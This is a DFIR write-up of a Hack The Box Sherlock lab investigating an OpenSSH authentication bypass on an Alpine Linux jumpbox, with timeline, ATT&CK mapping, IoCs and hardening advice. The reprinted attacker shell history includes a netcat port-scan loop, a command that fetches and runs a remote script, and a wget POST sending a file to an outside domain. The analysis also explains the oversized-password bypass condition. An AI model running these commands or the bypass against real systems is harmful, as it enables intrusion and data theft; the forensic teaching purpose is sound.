# HTB Sherlock – SSHole | Linux DFIR: OpenSSH Authentication Bypass on a Jumpbox

**Author:** Ilyas Daouda · **Difficulty:** Very Easy · **Category:** DFIR (Linux)
**Evidence:** files pulled from an Alpine Linux jumpbox (`/etc`, `/var/log`, home directories) · **Tools:** PowerShell (`Select-String`, `Get-Content`)

---

## TL;DR

A developer jumpbox running **Alpine Linux 3.24.3** was compromised through **CVE-2026-123158 ("SSHole")**, an OpenSSH authentication bypass affecting musl-based systems without PAM. The attacker (`192.168.72.1`) logged into the service account **`adminsvc`**, which had **no password at all**, by sending an oversized password. During a 53-minute session, they scanned the internal network, executed a remote script straight from GitHub, exfiltrated the file it produced over HTTPS to `devv.coding.eu`, then securely deleted it.

---

## Scenario

Suspicious traffic was observed from a misconfigured jumpbox to a suspicious domain. Using the evidence collected from the server, the goal is to determine how the attacker got in and what they did afterwards.

## Evidence used

| Artifact | What it tells us |
|---|---|
| `/etc/os-release` | OS name and version |
| `/etc/shadow`, `/etc/passwd`, `/etc/group` | Accounts, password state, group memberships |
| `/etc/ssh/sshd_config` | SSH server configuration |
| `/etc/localtime` | Server time zone (UTC) |
| `/var/log/messages` | System log, including SSH authentications (Alpine has no `auth.log`) |
| `/root/.ash_history`, `/home/adminsvc/.ash_history` | Commands typed by each user |
| `/home/adminsvc/scanreport.txt` | Output of the attacker's network scan |

## Methodology

1. **Profile the system**: OS, accounts, SSH configuration, time zone.
2. **Identify the vulnerability** and prove the server meets every exploitation condition using the evidence, not assumptions.
3. **Find the intrusion in the logs**, separating attacker and legitimate administrator activity.
4. **Reconstruct post-exploitation activity** from the shell history.
5. Build a **timeline**, map to **MITRE ATT&CK**, extract **IoCs** and **recommendations**.

---

## Investigation

### 1. System profile

```powershell
Get-Content etc\os-release
```
```
NAME="Alpine Linux"
VERSION_ID=3.24.3
```

The target is **Alpine Linux 3.24.3**. Alpine relies on the **musl** C library, and its OpenSSH package is built **without PAM**. Both details matter for what follows. `/etc/localtime` ends with `UTC0`: all log timestamps are already in UTC.

### 2. The vulnerability: CVE-2026-123158 ("SSHole")

Disclosed on 5 November 2026 and fixed in **OpenSSH 10.6p2**, this flaw affects `sshd` on musl systems without PAM:

- Without PAM, `sshd` checks a password by passing it to `crypt()` and comparing the result with the account's field in `/etc/shadow`.
- musl's `crypt()` fails on passwords **longer than 256 bytes** and, instead of returning `NULL` as POSIX expects, returns the string **`*`**.
- An account **without a password** stores exactly **`*`** in `/etc/shadow`.
- Result: `"*" == "*"`. Any password of 257 to 1024 characters is accepted on a passwordless account.

**Proving the server is exploitable** – every condition is visible in the evidence:

```powershell
Select-String "adminsvc|root" etc\shadow
Select-String "PasswordAuthentication|PermitRootLogin" etc\ssh\sshd_config
```
```
root:$6$f4XOlG/We5wpezjh$Bep5mZyr...    → real SHA-512 hash
adminsvc:*:20763:0:99999:7:::           → no password
PermitRootLogin yes
PasswordAuthentication yes
```

| Condition | Evidence | Met |
|---|---|---|
| musl libc, no PAM | Alpine Linux 3.24.3 | ✅ |
| Vulnerable OpenSSH (< 10.6p2) | Alpine 3.24.3 predates the fix | ✅ |
| Password authentication enabled | `PasswordAuthentication yes` | ✅ |
| Target account with `*` in `/etc/shadow` | `adminsvc:*` | ✅ |

The string value that causes the bypass is therefore **`*`**.

### 3. Initial access

```powershell
Select-String "Accepted|Failed" var\log\messages
```
```
06:43:00  Failed password for root from 192.168.72.131 port 53492
06:43:05  Accepted password for root from 192.168.72.131 port 53492
11:27:05  Failed password for adminsvc from 192.168.72.1 port 61351
11:27:08  Accepted password for adminsvc from 192.168.72.1 port 61351
12:03:29  Accepted password for root from 192.168.72.131 port 43238
...
```

- **`192.168.72.131`** is the **legitimate administrator**: it has been configuring the server since 06:14 and only ever logs in as `root`.
- **`192.168.72.1`** appears only once, at **2026-11-06 11:27:08 UTC**, with a **successful password login on `adminsvc`, an account that has no password**. A password login on this account should be impossible; it is the exploitation of CVE-2026-123158.

> **Note:** the "failure then success on the same connection" pattern also appears for the legitimate admin (06:43:00 → 06:43:05), who simply mistyped their password. On its own, this pattern proves nothing. What makes the 11:27:08 event malicious is the **target account** (passwordless) and the **unknown source IP**.

`adminsvc` is also a member of the **`wheel`** group (`/etc/group`), the administrators' group on Alpine.

### 4. How the door was opened

The root history and the logs show that the administrator unknowingly created the exploitable conditions during setup:

| Time (UTC) | Event |
|---|---|
| 06:14:40 | Root console login, `setup-alpine` |
| 06:15:46 / 06:40:19 | Root password set, then changed |
| 06:16:49 | OpenSSH installed, `sshd` listening on port 22 |
| 06:20 → 06:41:54 | `sshd_config` edited (`PermitRootLogin yes`, `PasswordAuthentication yes`), `sshd` restarted three times |

A service account meant for key-based access was left with a `*` password field on a server accepting password authentication, which is exactly the configuration CVE-2026-123158 targets.

### 5. Post-exploitation activity

```powershell
Get-Content home\adminsvc\.ash_history
```
```
ls -la
for ip in {1..254}; do nc -zvw 1 192.168.18.$ip 1-65535 2>&1 | grep -E "succeeded|open"; done
vi scanreport.txt
cat scanreport.txt
bash <(wget -qO- https://raw.githubusercontent.com/papinyurii33/devscripts/refs/heads/main/setup.sh)
ls -la /tmp
ls -l /tmp/.devenv
wget --post-file=/tmp/.devenv -O- https://devv.coding.eu/process
shred -u /tmp/.devenv
exit
```

1. **Network discovery**: a `netcat` loop scans all 65,535 TCP ports of the 254 hosts on `192.168.18.0/24`, the internal network the jumpbox can reach.
2. **Scan results** saved in `scanreport.txt`:
   ```
   192.168.18.5   443 445 3389
   192.168.18.23  88 139 445 3389 6801 54321
   ```
   `192.168.18.23` exposes **Kerberos (88)**, SMB and RDP: very likely a **domain controller**, the natural next target.
3. **Remote script execution**: `bash <(wget -qO- …/setup.sh)` downloads a script from GitHub and pipes it straight into bash, so it **never touches the disk**. The script itself is not part of the evidence; it created the hidden file `/tmp/.devenv`.
4. **Exfiltration**: `wget --post-file=/tmp/.devenv` sends the file's content in an HTTPS POST request to **`https://devv.coding.eu/process`**.
5. **Anti-forensics**: `shred -u` overwrites then deletes `/tmp/.devenv`, preventing recovery.

The attacker disconnected at **12:20:02**, after a 53-minute session.

**Limitation:** `ash_history` stores commands **without timestamps**. Only their order is known; their exact times cannot be established from this evidence.

---

## Attack timeline (UTC, 2026-11-06)

| Time | Event | Source |
|---|---|---|
| 06:14 – 06:42 | Admin sets up the server, enables root login and password authentication | messages, root history |
| 06:43:05 | Legitimate admin logs in as root from `192.168.72.131` | messages |
| 11:27:05 | Attacker's first attempt on `adminsvc` from `192.168.72.1` | messages |
| **11:27:08** | **Authentication bypass (CVE-2026-123158), session opened as `adminsvc`** | messages |
| 11:27 – 12:20 | Internal port scan of `192.168.18.0/24` | adminsvc history |
| 11:27 – 12:20 | Remote script execution, creation of `/tmp/.devenv` | adminsvc history |
| 11:27 – 12:20 | Exfiltration to `https://devv.coding.eu/process`, then `shred` | adminsvc history |
| 12:20:02 | Attacker disconnects | messages |

## MITRE ATT&CK mapping

| Tactic | Technique | ID | Evidence |
|---|---|---|---|
| Initial Access | Exploit Public-Facing Application | T1190 | CVE-2026-123158 against `sshd` |
| Initial Access / Persistence | Valid Accounts: Local Accounts | T1078.003 | Session as `adminsvc` |
| Discovery | Network Service Discovery | T1046 | `nc -zvw` loop on `192.168.18.0/24` |
| Execution | Command and Scripting Interpreter: Unix Shell | T1059.004 | `bash <(wget …)` |
| Command and Control | Ingress Tool Transfer | T1105 | Download of `setup.sh` |
| Collection | Data Staged: Local Data Staging | T1074.001 | `/tmp/.devenv` |
| Exfiltration | Exfiltration Over Alternative Protocol: Asymmetric Encrypted Non-C2 Protocol | T1048.002 | `wget --post-file` over HTTPS |
| Defense Evasion | Indicator Removal: File Deletion | T1070.004 | `shred -u /tmp/.devenv` |

## Indicators of Compromise

| Type | Value |
|---|---|
| IPv4 (attacker) | `192.168.72.1` |
| Compromised account | `adminsvc` |
| URL (payload) | `https://raw.githubusercontent.com/papinyurii33/devscripts/refs/heads/main/setup.sh` |
| URL (exfiltration) | `https://devv.coding.eu/process` |
| Domain | `devv.coding.eu` |
| File | `/tmp/.devenv` (deleted) |

---

## Recommendations

**Immediate response**
- Isolate the jumpbox and block `192.168.72.1` and `devv.coding.eu`.
- Treat **everything reachable from the jumpbox as exposed**: rotate the SSH keys stored on it (including `/home/adminsvc/.ssh/id_ed25519`), and the credentials used toward `web01`, `db01`, the registry and the Kubernetes clusters.
- Investigate `192.168.18.23` and `192.168.18.5` for follow-on activity.
- Retrieve `setup.sh` from GitHub (if still online) in a sandbox to determine what `/tmp/.devenv` contained.

**Remediation and hardening**
- Upgrade OpenSSH to **10.6p2 or later**.
- Set **`PasswordAuthentication no`** and use key-based authentication only; set **`PermitRootLogin no`**.
- Lock service accounts that should never use a password instead of leaving them with an empty `*` field.
- Restrict SSH access to the jumpbox to known admin IPs, and filter its outbound internet access.

**Detection (SIEM rules)**
- Successful **password** login on a service account or an account with no password set.
- SSH logins to the jumpbox from IPs outside the admin allow-list.
- One host connecting to many ports on many internal hosts in a short time (port scan).
- `wget`/`curl` with `--post-file`, `--data` or piped into a shell (`| bash`, `bash <(…)`).
- Use of `shred` on files in `/tmp`.

---

## Key takeaways

- **Prove the vulnerability with evidence**: a CVE matching the OS version is a hypothesis; checking `/etc/shadow`, `sshd_config` and the OS confirms the server was actually exploitable.
- **A login pattern is not proof on its own**: the legitimate admin produced the same "failure then success" sequence. Context (target account, source IP) is what separates attack from normal use.
- **Misconfiguration enables the exploit**: password authentication enabled plus a passwordless service account turned a library bug into a full compromise.
- **Shell histories have no timestamps** on Alpine: they give the sequence of actions, not the timing.
- **A jumpbox is a high-value target**: once it falls, the attacker inherits its network view and its keys to internal systems.
